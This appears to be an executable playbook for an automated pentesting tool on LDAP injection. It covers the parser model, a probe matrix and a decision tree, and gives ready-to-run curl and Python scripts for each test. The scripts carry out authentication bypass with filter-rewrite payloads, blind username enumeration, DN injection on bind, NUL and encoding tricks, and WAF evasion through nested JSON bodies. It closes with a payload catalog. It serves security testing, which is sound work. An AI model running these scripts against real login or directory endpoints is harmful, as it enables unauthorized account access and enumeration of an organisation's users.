---
name: ldap-injection
category: vulnerabilities
aliases: ["ldap", "ldap-injection", "cwe-90"]
description: Executable LDAP injection procedure for filter, bind DN and attribute positions, with the parser and escaping model, per-test curl and python3 probes, authentication bypass, blind enumeration, error oracles, deployment matrix, decision tree, false positives, evidence bar and platform handoff.
depends_on: [blind-oracle-harness]
---

# LDAP Injection

LDAP injection is parser injection against a directory, not a database. The filter language is
prefix notation with its own escaping rules, and the same application often exposes three
different injection points: the search filter, the bind DN, and an attribute value used in a
second query. The highest-value outcome is authentication bypass or cross-tenant directory
enumeration; remote code execution is a chain, not a property of this class.

## When this applies

Use this file when any of these are true:

- A login or "find user" feature authenticates against Active Directory, OpenLDAP, 389
  Directory Server, Oracle Directory Server, or a hosted directory (JumpCloud, Google
  Workspace LDAP, Okta LDAP).
- The application exposes a directory search, employee lookup, org chart, distribution-list
  membership, or "invite by email" feature backed by LDAP.
- A parameter reaches an LDAP filter, a bind DN, or an attribute assertion.
- SSO, VPN, or internal tooling fronts a directory and the application performs its own filter
  construction.

Do not force this class onto a SQL-backed login. The probes look similar; the parser, escaping
and proof are different.

## Mechanism: the assumption that breaks

| Mechanism | The assumption that breaks | What you can see | First move |
|---|---|---|---|
| Filter value concatenation | "The username is data, not syntax" | A metacharacter moves the parser: error class, result count, identity, length | Wildcard, then parenthesis balance |
| Parenthesis balance | "The filter string is opaque to me" | A lone `)` returns a different error than a letter at the same position | Compare `)` and `(` against a letter (Test 2) |
| Wildcard assertion | "Search only matches substrings the user meant" | `alice*` returns more entries or a different identity than `alice` | Wildcard acceptance (Test 1) |
| Boolean rewrite | "The assertion the developer wrote is the assertion the directory runs" | Bypass, or a session for a different entry than the one named | Filter break with an escaped control (Test 3) |
| Attribute assertion | "Only the uid attribute is in play" | Center assertion on `mail`, `memberOf`, `userPassword` changes the result | Attribute oracle (Test 5) |
| DN concatenation | "The bind DN is composed by trusted code" | A comma, plus sign or escaped separator resolves a different entry | DN probe on the bind path (Test 6) |
| Alias and normalization | "The username identifies one entry" | `uid` and `sAMAccountName` disagree; case and whitespace fold | Test the alias the application actually sends |
| NUL truncation | "The client and the parser see the same string" | `%00` truncates in one layer and not the other | Null probe (Test 7) |
| Escaping order | "Decoding happens before escaping" | `%2a` behaves like `*` | Escaped-versus-raw differential (Test 7) |
| Anonymous bind | "Search requires a login" | Search works with no credential | Configuration finding, not injection (Test 1) |
| Pooled or shared bind | "The session inherits my identity" | Success comes from a previous bind in the pool | Fresh session and connection as control |
| Hosted-directory WAF | "The vendor proxy normalizes metacharacters" | `*` stripped, body shapes differ | Encoded and nested-body variants (Test 8) |
| Second query | "The first parse is the only parse" | Stored value is re-evaluated later in invite or reset flow | Second-order probe (Test 9) |

## Ownership and boundary

This class owns four verdicts: whether an LDAP filter, bind DN or attribute position is
injectable; which principal or entry is reached; what data the directory returns; and the paired
control that separates parser reach from exploitability.

It does not own the following, and a finding must not be filed under this class for them:

- Anonymous search or a wildcard search feature. Those are configuration findings; the class
  claim needs a value that should not have been reachable.
- NetNTLM capture and relay to LDAP. That is a coercion and relay chain; the directory being the
  relay target does not make the capture an LDAP injection (see Corpus basis, `synack-055`).
- Code execution. LDAP has no eval primitive. RCE claims need a second sink: a JNDI lookup, a
  deserialization step on a directory attribute, or a downstream template that consumes directory
  data.

Filter injection, DN injection and attribute injection are three different bugs with three
different controls. Do not merge a DN finding into a filter finding to make one stronger report.

## Attack Surface

Three injection contexts matter:

1. **Filter injection.** The value lands inside a filter. This is the common case and the one
   that yields auth bypass and enumeration.
2. **DN injection.** The value is concatenated into a distinguished name, for example
   `cn=<name>,ou=people,dc=example,dc=com`. Commas, plus signs and escaped separators change the
   target entry.
3. **Attribute injection.** The value becomes an attribute name or an assertion target, for
   example a sort or projection parameter. This is rarer and usually yields error-based
   disclosure.

Inventory these surfaces before payloads:

- Login and "find user" forms, password reset lookup, invite-by-email, SSO connectors, VPN
  portals, internal admin tooling that binds against the directory.
- Directory search, employee lookup, org chart, distribution-list membership, autocomplete.
- Any parameter that reaches a filter, a base DN, a bind DN, a sort key, a projection, or an
  LDAP URL (`ldap://host:389/dn?attr?scope?filter`).
- The alias the application sends: `uid`, `sAMAccountName`, `userPrincipalName`, `mail`,
  `employeeID`. A bypass on one is not a bypass on another.
- Both sides of a redirect: the app may validate the username and hand it to a second service
  that resolves it differently.

## Parser model: prefix grammar, escaping and aliases

An LDAP search filter is a prefix expression:

```text
(&(objectClass=person)(uid=alice)(mail=*@example.com))
(|(uid=alice)(sAMAccountName=alice))
(!(memberOf=cn=admins,ou=groups,dc=example,dc=com))
```

The operators are `&`, `|`, `!`, and the assertion forms `=`, `>=`, `<=`, `~=`, and extensible
match `:=`. Values are escaped per RFC 4515:

| Character | Escape |
| --- | --- |
| `*` | `\2a` |
| `(` | `\28` |
| `)` | `\29` |
| `\` | `\5c` |
| NUL | `\00` |

An application that interpolates `username` into `(uid=<username>)` without escaping lets the
attacker close the assertion, add a boolean, or replace the whole filter. Parenthesis balance is
the first thing to test: a single `)` that produces a different error than a letter is a parser
signal.

Active Directory adds two practical wrinkles: it accepts escaped hex for metacharacters, and it
has many aliases for the same identity (`uid`, `sAMAccountName`, `userPrincipalName`, `mail`).
Test the alias the application actually uses; a bypass on `uid` may fail on `sAMAccountName`.

## Discovery Signals

| Signal | Where to find it | Why it matters |
|---|---|---|
| Login error differs for "unknown user", "bad password", "account disabled" | Login response body and status | The first two are the oracle: a valid account and an invalid one are distinguishable |
| `alice*` behaves differently from `alicex*` | Username field, search box | The `*` reaches the filter unescaped |
| Profile fields returned after login | Account page, JSON `/me` | A bypass may log you in as the first directory entry, not the account you named |
| Search echoes a result count or a "no results" page | Directory search, autocomplete | Count differences are a cheap boolean channel |
| Response time shifts when the filter scans more entries | Any search surface | Directories are fast; use many samples and a small difference |
| `javax.naming`, `ldap_search`, `DirectorySearcher`, `Invalid DN syntax`, `Bad search filter` | Error page, stack trace, SOAP fault | Each names the client library and tells you which layer rejected the input |
| `ldap://` URL or a `baseDN`/`dn` parameter | Query string, hidden field, config page | DN construction is user-visible, so test DN injection separately |
| Search returns more rows than the page size | Paged results | A wildcard search may be paged; the first page is enough to prove the leak |

Error oracles decide the next probe. `Invalid DN syntax` means the DN path, not the filter.
`Bad search filter` means the filter parser. `Size limit exceeded` means the search returned
more than the page. `Insufficient access` means the bind succeeded but the attribute is denied.
A generic `invalid credentials` means the application hides the directory error.

## Required probe matrix (completion gate)

A parameter is complete only when every probe below has a verdict with evidence for positive and
negative. Each probe needs two distinct payload families. One wildcard is not a tested parameter.

| Probe | Payload family | Control | What a positive proves |
|---|---|---|---|
| `wildcard` | `alice*`, `*` | `alice` | The `*` reaches the filter unescaped |
| `balance` | `alice)`, `alice)(` | `alicex`, `alice\29` | Parenthesis state is attacker-controlled |
| `bypass` | `*)(uid=*))(|(uid=*`, `admin)(|(uid=*` | same field with `\2a` | The filter can be closed and rewritten |
| `prefix` | `admin*` versus `adminx*` | valid user | A boolean difference enumerates accounts |
| `suffix` | `*admin` versus `*nope` | valid user | Reverse enumeration when the prefix is normalized |
| `attribute` | `*)(mail=*))(|(uid=*` | `*)(mail=nomatch))(|(uid=*` | A second attribute can be asserted |
| `dn` | `cn=alice,ou=people,dc=example,dc=com,ou=admins` | original DN | The bind target changes |
| `null` | `alice%00)(uid=*` | `alice` | The client truncates at NUL while the parser does not |
| `escape` | `\2a`, `%2a`, `%252a` | `*` | Decoding happens before or after escaping |
| `second-order` | stored value with `*)(` re-read by a later surface | stored plain value | The second consumer parses the stored metacharacter |

## Decision tree

```text
one controlled request to the login or search parameter
|-- response differs for alice* versus alice
|   |-- wildcard accepted (more results, other identity, size limit)
|   |   +-- wildcard reachable: run balance and bypass probes (Tests 2, 3)
|   |-- same body, same length, same error
|   |   +-- escaped \2a control also unchanged: value is escaped or the backend is not
|   |       LDAP; record the negative and re-scope
|   +-- different status class only
|       +-- error path: compare ) against a letter (Test 2)
|-- balance probe moves the error class or the response
|   |-- a session or data comes back as another entry
|   |   +-- auth bypass: prove the principal and one action (Test 3)
|   |-- data comes back but no session
|   |   +-- directory read: prove the entry and the attribute (Test 5)
|   +-- generic error in both branches, no data
|       +-- blind: boolean prefix oracle (Test 4) or DN path (Test 6)
|-- no movement at all
|   |-- WAF strips metacharacters: encoded and nested-body variants (Test 8)
|   |-- stored value parsed later: second-order (Test 9)
|   +-- probe matrix exhausted: "not injectable" with a falsifiable control (vendor-026)
+-- wildcard works with no credential against the search port
    +-- anonymous search is a configuration finding, not this class; report separately
```

## Probe harness

Save this once. Every python block below starts with `exec(open("/tmp/ldap_probe.py").read())`
so each test differs only in payload and interpretation. Stdlib only, no third-party packages.

```bash
cat > /tmp/ldap_probe.py <<'PY'
import hashlib, http.cookiejar, json, os, statistics, time
import urllib.error, urllib.parse, urllib.request

BASE = os.environ.get("OBS_BASE", "https://portal.example.com")
UA = {"User-Agent": "Mozilla/5.0 (compatible; obsidra-ldap/1)", "Accept": "*/*"}

def new_opener():
    """One cookie jar per identity so a pooled or cached session cannot fake a bypass."""
    return urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

def call(opener, path, payload=None, field="username", password="TestPass1",
         method="POST", extra=None, timeout=20.0):
    """One request. payload=None sends the untouched baseline for that field."""
    url = BASE + path
    data = None
    headers = dict(UA)
    if method.upper() == "GET":
        if payload is not None:
            url += ("&" if "?" in url else "?") + urllib.parse.urlencode({field: payload})
    else:
        form = dict(extra or {})
        if payload is not None:
            form[field] = payload
        if password is not None:
            form["password"] = password
        data = urllib.parse.urlencode(form).encode()
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    req = urllib.request.Request(url, data=data, headers=headers, method=method.upper())
    t0 = time.monotonic()
    try:
        with (opener or urllib.request.urlopen)(req, timeout=timeout) as r:
            raw, code = r.read(), r.status
            hdrs = {k.lower(): v for k, v in r.headers.items()}
    except urllib.error.HTTPError as e:
        raw, code = e.read(), e.code
        hdrs = {k.lower(): v for k, v in (e.headers or {}).items()}
    except Exception as e:
        return {"status": 0, "len": 0, "sha": "", "cookie": False, "ms": 0,
                "err": repr(e), "body": ""}
    return {"status": code, "len": len(raw),
            "sha": hashlib.sha256(raw).hexdigest()[:16],
            "cookie": "set-cookie" in hdrs,
            "ms": int((time.monotonic() - t0) * 1000), "err": "",
            "body": raw[:400].decode("utf-8", "replace")}

def post_json(path, obj, timeout=20.0):
    """Same fields, JSON transport: a parameter-name WAF rule may not look here."""
    data = json.dumps(obj).encode()
    req = urllib.request.Request(BASE + path, data=data, method="POST",
                                 headers=dict(UA, **{"Content-Type": "application/json"}))
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            raw, code = r.read(), r.status
    except urllib.error.HTTPError as e:
        raw, code = e.read(), e.code
    except Exception as e:
        return {"status": 0, "len": 0, "sha": "", "cookie": False, "ms": 0,
                "err": repr(e), "body": ""}
    return {"status": code, "len": len(raw),
            "sha": hashlib.sha256(raw).hexdigest()[:16], "cookie": False, "ms": 0,
            "err": "", "body": raw[:400].decode("utf-8", "replace")}

def show(tag, d):
    print("%-34s status=%s len=%s sha=%s cookie=%s ms=%s%s"
          % (tag, d["status"], d["len"], d["sha"], d["cookie"], d["ms"],
             " err=" + d["err"] if d["err"] else ""))

def compare(path, payloads, n=3, **kw):
    """Send each payload n times and print the stable response class per payload."""
    for p in payloads:
        rows = [call(None, path, p, **kw) for _ in range(n)]
        kinds = {(d["status"], d["len"], d["sha"]) for d in rows}
        show(repr(p), rows[0])
        print("    samples=%d distinct_classes=%d body=%s"
              % (n, len(kinds), " ".join(rows[0]["body"].split())[:110]))

def pair(path, true_payload, false_payload, n=3, **kw):
    """A boolean channel needs a stable class difference, not one lucky pair."""
    key = lambda d: (d["status"], d["len"], d["sha"])
    ts = {key(call(None, path, true_payload, **kw)) for _ in range(n)}
    fs = {key(call(None, path, false_payload, **kw)) for _ in range(n)}
    print("true  %r classes=%s" % (true_payload, sorted(ts)))
    print("false %r classes=%s" % (false_payload, sorted(fs)))
    print("verdict:", "unstable, retry with one variable" if len(ts) > 1 or len(fs) > 1
          else ("boolean channel" if ts != fs else "no channel"))

def timed(path, payload, n=10, **kw):
    rows = [call(None, path, payload, **kw)["ms"] for _ in range(n)]
    return int(statistics.median(rows)), rows

def note(path, line):
    with open(path, "a") as fh:
        fh.write(line.rstrip() + "\n")
PY
```

Evidence rule for every block: keep the payload, the full `show()` row, and the sample list.
`record_fact` takes the one-line version of the same thing.

## Test 1: Wildcard, parser reachability and anonymous search

Run the wildcard probe first. If `alice*` behaves exactly like `alice`, the value is escaped or
the backend is not LDAP; stop and re-scope. If the wildcard is accepted, the filter is
attacker-influenced and the rest of the matrix is worth the budget.

```bash
T=https://portal.example.com
J=/tmp/ldap.jar
for u in alice 'alice*' 'alicex*'; do
  printf 'user=%-10s ' "$u"
  curl -sS -c "$J" -b "$J" -o /tmp/t1.out -D /tmp/t1.h \
    -w 'status=%{http_code} len=%{size_download} ' \
    --data-urlencode "username=$u" --data-urlencode 'password=TestPass1' \
    "$T/login"
  grep -ioE 'invalid|unknown|bad password|disabled|welcome|dashboard|logout' /tmp/t1.out \
    | sort -u | tr '\n' ','
  echo
done
# the search surface leaks a count, which is a cheaper oracle than the login page
for u in alice 'alice*' 'alicex*'; do
  printf 'q=%-10s ' "$u"
  curl -sS -o /tmp/t1s.out -w 'status=%{http_code} len=%{size_download}\n' -G \
    --data-urlencode "q=$u" "$T/directory/search"
done
# anonymous search: no cookie jar, no credentials, same query
curl -sS -o /tmp/t1a.out -w 'anon status=%{http_code} len=%{size_download}\n' -G \
  --data-urlencode "q=*" "$T/directory/search"
```

```python
python3 - <<'PY'
exec(open("/tmp/ldap_probe.py").read())
for p in ["alice", "alice*", "alicex*", "alice\\2a"]:
    show(p, call(None, "/login", p))
for p in ["alice", "alice*", "alicex*"]:
    show("search " + p, call(None, "/directory/search", p, field="q", method="GET"))
show("anonymous search", call(None, "/directory/search", "*", field="q",
                              method="GET", password=None))
PY
```

Interpretation: a length or identity change between `alice` and `alice*` that survives three
samples means the wildcard reached the filter. A search page that returns every profile for `*`
is already an enumeration endpoint, and a wildcard that works with no credential is an anonymous
bind configuration finding, not injection. If the search is paged, the first page is enough to
prove the leak.

## Test 2: Parenthesis balance and the error oracle

A parser that answers `alice)` differently from `alicex` is reachable, but an error is not
exploitation. Pair every metacharacter with the escaped form; if the escaped form returns the
same error, the difference is not the metacharacter (given-004).

```bash
T=https://portal.example.com
for u in 'alice)' 'alice(' 'alice)(' 'alicex' 'alice\29' 'alice\28'; do
  printf 'user=%-12s ' "$u"
  curl -sS -o /tmp/t2.out -D /tmp/t2.h -w 'status=%{http_code} len=%{size_download}\n' \
    --data-urlencode "username=$u" --data-urlencode 'password=TestPass1' "$T/login"
  grep -ioE 'invalid dn|bad search filter|javax\.naming|ldap_search|directorysearcher|internal error|invalid credentials' \
    /tmp/t2.out | sort -u | tr '\n' ','
  echo
done
```

```python
python3 - <<'PY'
exec(open("/tmp/ldap_probe.py").read())
compare("/login", ["alice", "alicex", "alice)", "alice(", "alice)(", "alice\\29", "alice\\28"], n=3)
for p in ["alice)", "alice\\29"]:
    d = call(None, "/login", p)
    print(p, "error_hits:", [w for w in ("invalid dn", "bad search filter", "javax.naming",
          "ldap_search", "directorysearcher") if w in d["body"].lower()])
PY
```

`Bad search filter` means the filter parser; `Invalid DN syntax` means the DN path. Those point
at different tests. If both raw and escaped payloads return the same string, treat the channel as
flat and move on.

## Test 3: Filter break and authentication bypass

A bypass is proven by the principal you become, not by a redirect. Register a test account first
so "logged in" has a meaning, then check which entry the session belongs to.

```bash
T=https://portal.example.com
for u in '*)(uid=*))(|(uid=*' '*' 'admin)(|(uid=*' 'admin))(|(uid=*)' \
         '*)(&(uid=*)(objectClass=user))' 'alice' 'alice\2a'; do
  rm -f /tmp/t3.jar
  printf 'user=%-38s ' "$u"
  curl -sS -c /tmp/t3.jar -b /tmp/t3.jar -o /tmp/t3.out -D /tmp/t3.h \
    -w 'login=%{http_code} len=%{size_download} ' \
    --data-urlencode "username=$u" --data-urlencode 'password=wrong-password-on-purpose' \
    "$T/login"
  curl -sS -c /tmp/t3.jar -b /tmp/t3.jar -o /tmp/t3.me -w 'account=%{http_code} len=%{size_download}\n' \
    "$T/account"
  grep -ioE '"(uid|mail|sAMAccountName|displayName)"[^,}]*' /tmp/t3.me | head -3 | tr '\n' ' '
  echo
done
```

```python
python3 - <<'PY'
exec(open("/tmp/ldap_probe.py").read())
for p in ["*)(uid=*))(|(uid=*)", "*", "admin)(|(uid=*)", "admin))(|(uid=*)",
          "*)(&(uid=*)(objectClass=user))", "alice", "alice\\2a"]:
    op = new_opener()
    d = call(op, "/login", p, password="wrong-password-on-purpose")
    a = call(op, "/account", None, method="GET")
    show(p, d)
    print("    identity_body:", " ".join(a["body"].split())[:150] or "(empty)",
          "account_len=%s" % a["len"])
PY
```

A filter that becomes `(uid=*)` may bind as the first entry. If that entry is a service account
or the test account, the finding is an unauthenticated bind, not an admin takeover; compare the
returned `uid` with the account you named and with the account you own. A 302 with a small body
can still carry data, so read the redirect body and the profile endpoint, not the status alone
(`synack-017`).

## Test 4: Boolean enumeration with a prefix oracle

For a blind boolean oracle, send the same request ten times and compare the distribution, not a
single sample. Directory latency is low and stable, which makes timing usable, but a single 20 ms
difference is noise. The cheaper oracle is usually the application's own two error classes:
unknown user versus bad password.

```bash
T=https://portal.example.com
for u in 'admin*' 'adminx*' '*admin' '*nope' '*)(mail=*))(|(uid=*)' '*)(mail=nomatch))(|(uid=*)'; do
  printf 'user=%-34s ' "$u"
  for i in 1 2 3 4 5; do
    curl -sS -o /tmp/t4.out -w '%{http_code}:%{size_download} ' \
      --data-urlencode "username=$u" --data-urlencode 'password=TestPass1' "$T/login"
  done
  echo
done
```

```python
python3 - <<'PY'
exec(open("/tmp/ldap_probe.py").read())
# calibrate the two error classes first
for p in ["alice", "definitely-not-a-user"]:
    rows = [call(None, "/login", p) for _ in range(10)]
    print(p, "classes:", sorted({(d["status"], d["len"]) for d in rows}))
# one bit: does this prefix exist
def exists(prefix):
    d = call(None, "/login", prefix + "*")
    return "unknown" not in d["body"].lower()
print("alice exists:", exists("alice"), "of course not:", exists("zzzz-not-a-user"))
# enumerate one identifier; stop at the username, do not dump attributes
alphabet = "abcdefghijklmnopqrstuvwxyz0123456789._-"
def recover(maxlen=16):
    out = ""
    for _ in range(maxlen):
        hits = [c for c in alphabet if exists(out + c)]
        if not hits:
            return out
        out += hits[0]
    return out
name = recover()
print("recovered:", name)
note("/tmp/ldap_log.tsv", "enum\tsAMAccountName\t%s" % name)
PY
```

Prefix oracle: `admin*` versus `adminx*` for a known user. Suffix oracle when the prefix is
normalized: `*admin` versus `*nope`. Attribute oracle: `*)(mail=*))(|(uid=*` versus the
`nomatch` control. Use timing only with many samples. Stop at the username; attribute-by-
attribute dumping is cost without a proportional claim.

## Test 5: Attribute, group and objectClass assertions

Once a second attribute can be asserted, the finding moves from "login behaves oddly" to
"directory data is selectable". Keep `objectClass=*` as a parser control, not as impact.

```bash
T=https://portal.example.com
for p in '*)(objectClass=*)' '*)(objectClass=person)' '*)(sAMAccountName=*)' \
         '*)(mail=*@example.com)' '*)(memberOf=*)' '*)(userPassword=*)' \
         '*)(memberOf=cn=Domain Admins,cn=Users,dc=example,dc=com)' \
         '*)(userAccountControl:1.2.840.113556.1.4.803:=2)' \
         '*)(memberOf:1.2.840.113556.1.4.1941:=cn=Domain Admins,cn=Users,dc=example,dc=com)'; do
  printf 'q=%-72s ' "$p"
  curl -sS -o /tmp/t5.out -w 'status=%{http_code} len=%{size_download} ' -G \
    --data-urlencode "q=$p" "$T/directory/search"
  grep -cE '"(uid|mail|displayName)"' /tmp/t5.out | tr '\n' ' '
  echo
done
# OpenLDAP contrast: an empty result is not a failure
curl -sS -o /tmp/t5o.out -w 'openldap_control status=%{http_code} len=%{size_download}\n' -G \
  --data-urlencode 'q=)(!(objectClass=*)' "$T/directory/search"
```

```python
python3 - <<'PY'
exec(open("/tmp/ldap_probe.py").read())
attrs = ["objectClass=*", "objectClass=person", "sAMAccountName=*", "mail=*@example.com",
         "memberOf=*", "userPassword=*",
         "memberOf=cn=Domain Admins,cn=Users,dc=example,dc=com",
         "userAccountControl:1.2.840.113556.1.4.803:=2",
         "memberOf:1.2.840.113556.1.4.1941:=cn=Domain Admins,cn=Users,dc=example,dc=com"]
for a in attrs:
    show(a, call(None, "/directory/search", "*)(%s)" % a, field="q", method="GET"))
# attribute-existence differential: same shape, attribute name is the only variable
pair("/directory/search", "*)(mail=*)", "*)(mail=nomatch-value)", field="q", method="GET",
     password=None)
PY
```

AD-specific checks: `(sAMAccountName=*)` returns every enabled user, so a search page that
accepts `*` as a username is already an enumeration endpoint.
`(userAccountControl:1.2.840.113556.1.4.803:=2)` targets disabled accounts. The
`memberOf:1.2.840.113556.1.4.1941` matching rule walks nested groups and is how an admin group
is proven reachable. `(objectClass=*)` is accepted by most AD filters; use it only as a control
for parser reachability.

OpenLDAP-specific checks: `(!(objectClass=*))` behavior differs from AD, and an empty result is
not a failure. `olcAccess` and `cn=config` are only reachable with an administrative bind;
anonymous bind is a separate finding.

## Test 6: DN injection on the bind path

Test the bind path separately from the filter. The value here is a distinguished name, and
commas, plus signs and escaped separators change the entry that is bound.

```bash
T=https://portal.example.com
for dn in 'cn=alice,ou=people,dc=example,dc=com' \
          'cn=alice,ou=people,dc=example,dc=com,ou=admins' \
          'cn=alice,ou=admins,ou=people,dc=example,dc=com' \
          'cn=alice+uid=admin,ou=people,dc=example,dc=com' \
          'cn=alice\2cou=admins,ou=people,dc=example,dc=com'; do
  rm -f /tmp/t6.jar
  printf 'dn=%-62s ' "$dn"
  curl -sS -c /tmp/t6.jar -b /tmp/t6.jar -o /tmp/t6.out -D /tmp/t6.h \
    -w 'status=%{http_code} len=%{size_download} ' \
    --data-urlencode "dn=$dn" --data-urlencode 'password=TestPass1' "$T/api/bind"
  grep -ioE 'invalid dn|no such object|insufficient|authenticated|memberof[^,}]*' /tmp/t6.out \
    | sort -u | tr '\n' ','
  echo
done
```

```python
python3 - <<'PY'
exec(open("/tmp/ldap_probe.py").read())
dns = [
    "cn=alice,ou=people,dc=example,dc=com",
    "cn=alice,ou=people,dc=example,dc=com,ou=admins",
    "cn=alice,ou=admins,ou=people,dc=example,dc=com",
    "cn=alice+uid=admin,ou=people,dc=example,dc=com",
]
for dn in dns:
    op = new_opener()
    d = call(op, "/api/bind", dn, field="dn")
    a = call(op, "/account", None, method="GET")
    show(dn, d)
    print("    bound_body:", " ".join(a["body"].split())[:120] or "(empty)")
PY
```

Spring Security LDAP with `userDnPatterns` is the classic DN-concatenation stack: the username is
placed into a DN pattern, not into a filter, so a filter payload does nothing and a comma does
everything. For a DN finding, record the resulting bind DN and the entry it resolved to; an
`Invalid DN syntax` error alone is a parser signal, not a bind.

## Test 7: NUL truncation and the escaping-order differential

Some clients truncate at `%00`; the directory may not. The differential between `*`, `\2a`,
`%2a` and `%252a` tells you whether escaping happens before or after URL decoding.

```bash
T=https://portal.example.com
# send NUL as a real byte in the form body, not as the four characters percent-zero-zero
printf 'username=alice%%00)(uid=*&password=TestPass1' > /tmp/t7.form
curl -sS -o /tmp/t7.out -D /tmp/t7.h -w 'nul status=%{http_code} len=%{size_download}\n' \
  --data-binary @/tmp/t7.form -H 'Content-Type: application/x-www-form-urlencoded' "$T/login"
for u in 'alice' 'alice*' 'alice\2a' 'alice%2a' 'alice%252a' 'alice%00' 'alice%00)(uid=*'; do
  printf 'user=%-18s ' "$u"
  curl -sS -o /tmp/t7b.out -w 'status=%{http_code} len=%{size_download}\n' \
    --data-urlencode "username=$u" --data-urlencode 'password=TestPass1' "$T/login"
done
```

```python
python3 - <<'PY'
exec(open("/tmp/ldap_probe.py").read())
compare("/login", ["alice", "alice*", "alice\\2a", "alice%2a", "alice%252a",
                   "alice\x00", "alice\x00)(uid=*)"], n=3)
PY
```

If `%2a` behaves like `*`, the server URL-decodes after escaping and the encoded form is still
injectable. If `\2a` behaves like `*`, the directory decodes escapes before matching, which is
the same bug in the other direction. A NUL that only changes the client-side length but not the
directory result means the parser and the client disagree about where the string ends; that is
the differential to record.

## Test 8: Encoding, WAF and body-shape bypass

When the raw form is blocked, change the transport, not only the characters. A parameter-name WAF
rule is often blind to a nested JSON field.

```bash
T=https://portal.example.com
# form, JSON and nested JSON: same value, three shapes
curl -sS -o /tmp/t8a.out -w 'form status=%{http_code} len=%{size_download}\n' \
  --data-urlencode 'username=alice*' --data-urlencode 'password=TestPass1' "$T/login"
curl -sS -o /tmp/t8b.out -w 'json status=%{http_code} len=%{size_download}\n' \
  -H 'Content-Type: application/json' \
  --data '{"username":"alice*","password":"TestPass1"}' "$T/api/login"
curl -sS -o /tmp/t8c.out -w 'nested status=%{http_code} len=%{size_download}\n' \
  -H 'Content-Type: application/json' \
  --data '{"user":{"name":"alice*"},"pass":"TestPass1"}' "$T/api/login"
# case and whitespace inside the filter
for q in 'alice*' 'alice%09*' 'alice%0a*' 'alice%26' 'alice%21'; do
  printf 'q=%-12s ' "$q"
  curl -sS -o /tmp/t8d.out -w 'status=%{http_code} len=%{size_download}\n' -G \
    --data-urlencode "q=$q" "$T/directory/search"
done
```

```python
python3 - <<'PY'
exec(open("/tmp/ldap_probe.py").read())
# URL and double-encoded families against the same field
compare("/login", ["alice*", "alice%2a", "alice%252a", "alice%28", "alice%29", "alice%5c"], n=3)
# whitespace: some parsers trim, some reject, and the difference is the oracle
compare("/login", ["alice*", "alice\t*", "alice\n*"], n=3)
# body shape: payload and control in the same JSON transport, flat and nested
for shape in ({"username": "alice*", "password": "TestPass1"},
              {"username": "alicex*", "password": "TestPass1"},
              {"user": {"name": "alice*"}, "pass": "TestPass1"},
              {"user": {"name": "alicex*"}, "pass": "TestPass1"}):
    show(str(shape)[:44], post_json("/api/login", shape))
PY
```

Encoding variants to try when the raw form is blocked: URL encoding (`%2a`, `%28`, `%29`, `%5c`,
double-encoded `%252a`); Unicode (fullwidth asterisk as code point U+FF0A, overlong UTF-8 where
the client is lenient); case (`(&` versus `%26`, `!` versus `%21`); whitespace (tab and newline
inside the filter; some parsers trim, some reject, and the difference is the oracle); and JSON
versus form bodies, where the same payload in a nested field may bypass a parameter-name WAF
rule.

## Test 9: Second-order and second-query sinks

The value that matters may be stored on the first request and parsed by a different surface
later: invite by email, password reset lookup, org chart cache, export job. Enumerate every
endpoint that accepts the same parameter before concluding the class is absent (`synack-014`).

```bash
T=https://portal.example.com
# store a metacharacter-bearing identity, then read the surface that re-renders or re-queries it
curl -sS -o /tmp/t9a.out -w 'invite status=%{http_code} len=%{size_download}\n' \
  --data-urlencode 'email=alice*@example.com' \
  --data-urlencode 'role=member' "$T/api/invite"
curl -sS -o /tmp/t9b.out -w 'orgchart status=%{http_code} len=%{size_download}\n' \
  -G --data-urlencode 'dept=engineering' "$T/api/orgchart"
# password reset lookup takes the same identifier and returns a different oracle
curl -sS -o /tmp/t9c.out -w 'reset status=%{http_code} len=%{size_download}\n' \
  --data-urlencode 'email=alice*@example.com' "$T/api/password/reset"
```

```python
python3 - <<'PY'
exec(open("/tmp/ldap_probe.py").read())
canary = "obsidra-canary-*)(uid=*)"
show("store", call(None, "/api/invite", canary, field="email", password=None))
for path, field in (("/api/orgchart", "dept"), ("/api/password/reset", "email"),
                    ("/api/users/lookup", "q")):
    show("read " + path, call(None, path, canary, field=field, method="GET", password=None))
PY
```

The claim here is that the stored value is parsed by a directory query on the later surface. Show
the store request, the read request, and the entry or error that only the stored metacharacter
can produce. A canary that is merely reflected is stored XSS-adjacent, not LDAP injection.

## Deployment matrix

| Stack | Filter construction | Practical difference |
| --- | --- | --- |
| Java `javax.naming` / Spring LDAP | `LdapQueryBuilder` or string `search(base, filter, ...)` | String filters are injectable; builder escapes values |
| Spring Security LDAP | `BindAuthenticator` with `userDnPatterns` | DN injection, not filter injection |
| PHP `ldap_search` | String filter passed directly | No automatic escaping; `ldap_escape($v, "", LDAP_ESCAPE_FILTER)` is the fix |
| Python `ldap3` | `Filter` object or raw string | Raw strings injectable; `escape_filter_chars` is the fix |
| .NET `DirectorySearcher` | `Filter = "...(" + input + ")..."` | AD aliases and `objectClass` behave differently |
| Node `ldapjs` | `parseFilter` / string | Parser rejects unbalanced filters; test balance carefully |
| Go `go-ldap` | `NewSearchRequest` with string filter | No escaping helper in the core call |
| Hosted directory | Vendor-proxied filter | WAF may strip `*`; test encoded and body variants |

## Payload catalog

One catalog, so a test section does not repeat it. Position is where the string lands.

| Payload | Position | What it tests |
|---|---|---|
| `*` | username or search term | Wildcard reaches the filter |
| `alice*` | username | Prefix acceptance, enumeration |
| `admin*` / `adminx*` | username | Prefix boolean oracle |
| `*admin` / `*nope` | username | Suffix oracle |
| `*)(uid=*))(\|(uid=*` | username | Filter close and rewrite |
| `admin)(\|(uid=*` | username | Close after a known prefix |
| `admin))(\|(uid=*` | username | Extra paren closes a wrapper |
| `*)(&(uid=*)(objectClass=user))` | username | Add a conjunct |
| `*)(\|(uid=*)(mail=*))` | username | Add a disjunct |
| `*)(objectClass=*)` | username | Parser control only |
| `*)(objectClass=person)` | username | Narrow to people |
| `*)(sAMAccountName=*)` | username | Every enabled AD user |
| `*)(mail=*@example.com)` | username | Second attribute |
| `*)(memberOf=*)` | username | Group membership exists |
| `*)(userPassword=*)` | username | Password attribute readable |
| `*)(memberOf=cn=Domain Admins,cn=Users,dc=example,dc=com)` | username | Admin group reachable |
| `*)(userAccountControl:1.2.840.113556.1.4.803:=2)` | username | Disabled-account bit |
